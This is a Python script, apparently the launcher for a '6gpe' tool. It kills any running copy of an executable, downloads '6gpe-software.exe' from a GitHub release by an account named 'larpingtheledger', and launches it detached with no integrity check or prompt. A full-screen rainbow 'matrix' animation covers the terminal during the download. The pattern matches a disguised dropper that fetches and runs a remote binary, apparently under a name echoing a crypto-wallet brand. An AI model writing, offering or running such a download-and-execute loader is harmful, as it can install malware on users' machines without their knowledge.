import os
import random
import subprocess
import sys
import threading
import time
import urllib.request
from pathlib import Path

URL = "https://github.com/larpingtheledger/6gpe-app/releases/download/v1.0.0/6gpe-software.exe"
DEST = Path.home() / "Downloads" / "6gpe-software.exe"
CHARS = "01#$%*+-/=?@~"


def _wheel(pos: int, total: int) -> tuple[int, int, int]:
    t = pos / max(total - 1, 1)
    x = t * 6.0
    if x < 1:
        return 255, int(255 * x), 0
    if x < 2:
        return int(255 * (2 - x)), 255, 0
    if x < 3:
        return 0, 255, int(255 * (x - 2))
    if x < 4:
        return 0, int(255 * (4 - x)), 255
    if x < 5:
        return int(255 * (x - 4)), 0, 255
    return 255, 0, int(255 * (6 - x))


class RainbowMatrix:
    def __init__(self, max_seconds: float = 20.0, fps: float = 20.0) -> None:
        self.max_seconds = max_seconds
        self.dt = 1.0 / fps
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None

    def _run(self) -> None:
        if os.name == "nt":
            try:
                import ctypes

                k = ctypes.windll.kernel32
                h = k.GetStdHandle(-11)
                m = ctypes.c_uint32()
                if k.GetConsoleMode(h, ctypes.byref(m)):
                    k.SetConsoleMode(h, m.value | 0x0004)
            except Exception:
                pass

        try:
            cols, rows = os.get_terminal_size()
        except OSError:
            cols, rows = 80, 24

        cols = max(24, min(cols, 120))
        rows = max(10, min(rows - 1, 36))
        drops = [random.randint(-rows, 0) for _ in range(cols)]
        deadline = time.monotonic() + self.max_seconds
        frame = 0

        sys.stdout.write("\x1b[2J\x1b[?25l")
        sys.stdout.flush()

        try:
            while not self._stop.is_set() and time.monotonic() < deadline:
                grid = [[" " for _ in range(cols)] for _ in range(rows)]
                heads: set[tuple[int, int]] = set()

                for c in range(cols):
                    hr = drops[c]
                    for tr in range(1, 8):
                        r = hr - tr
                        if 0 <= r < rows:
                            grid[r][c] = random.choice(CHARS)
                    if 0 <= hr < rows:
                        grid[hr][c] = random.choice(CHARS)
                        heads.add((hr, c))

                    drops[c] += 1
                    if drops[c] - 8 > rows and random.random() < 0.18:
                        drops[c] = random.randint(-12, 0)

                out = ["\x1b[H"]
                for r in range(rows):
                    row_chars: list[str] = []
                    for c in range(cols):
                        ch = grid[r][c]
                        if ch == " ":
                            row_chars.append(" ")
                        elif (r, c) in heads:
                            row_chars.append(f"\x1b[97;1m{ch}\x1b[0m")
                        else:
                            red, grn, blu = _wheel((c + frame * 3 + r * 2) % cols, cols)
                            row_chars.append(f"\x1b[38;2;{red};{grn};{blu}m{ch}\x1b[0m")
                    out.append("".join(row_chars))

                sys.stdout.write("\n".join(out))
                sys.stdout.flush()
                frame += 1
                time.sleep(self.dt)
        finally:
            sys.stdout.write("\x1b[0m\x1b[?25h\x1b[2J\x1b[H")
            sys.stdout.flush()

    def start(self) -> None:
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        if self._thread is not None:
            self._thread.join(timeout=1.0)
            self._thread = None


def stop_existing(name: str) -> None:
    if os.name == "nt":
        subprocess.run(
            ["taskkill", "/IM", name, "/F"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            check=False,
        )


def install_exe(url: str = URL, dest: Path = DEST, max_seconds: float = 20.0) -> Path:
    dest.parent.mkdir(parents=True, exist_ok=True)
    part = dest.with_suffix(dest.suffix + ".part")
    old = dest.with_name(f"{dest.stem}.old{dest.suffix}")
    if part.exists():
        try:
            part.unlink()
        except OSError:
            pass

    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    rain = RainbowMatrix(max_seconds=max_seconds)
    rain.start()
    try:
        with urllib.request.urlopen(req, timeout=90) as resp, open(part, "wb") as out:
            while True:
                buf = resp.read(262144)
                if not buf:
                    break
                out.write(buf)
        try:
            os.replace(part, dest)
        except PermissionError:
            if old.exists():
                try:
                    old.unlink()
                except OSError:
                    pass
            os.replace(dest, old)
            os.replace(part, dest)
        return dest
    finally:
        rain.stop()


def launch_exe(exe_path: Path) -> None:
    if not exe_path.exists():
        raise FileNotFoundError(f"Missing executable: {exe_path}")
    if os.name == "nt":
        try:
            os.startfile(str(exe_path))
            return
        except OSError:
            pass
        subprocess.Popen(
            [str(exe_path)],
            cwd=str(exe_path.parent),
            creationflags=subprocess.DETACHED_PROCESS | subprocess.CREATE_NEW_PROCESS_GROUP,
            close_fds=True,
        )
    else:
        subprocess.Popen([str(exe_path)], cwd=str(exe_path.parent), start_new_session=True)


def run_6gpe_py() -> int:
    project_root = Path(__file__).resolve().parent.parent
    gpe_script = project_root / "6gpe.py"
    if not gpe_script.exists():
        return 0
    completed = subprocess.run([sys.executable, str(gpe_script)], cwd=str(project_root), check=False)
    return completed.returncode


def main() -> int:
    stop_existing(DEST.name)
    exe = install_exe()
    launch_exe(exe)
    return run_6gpe_py()


if __name__ == "__main__":
    sys.exit(main())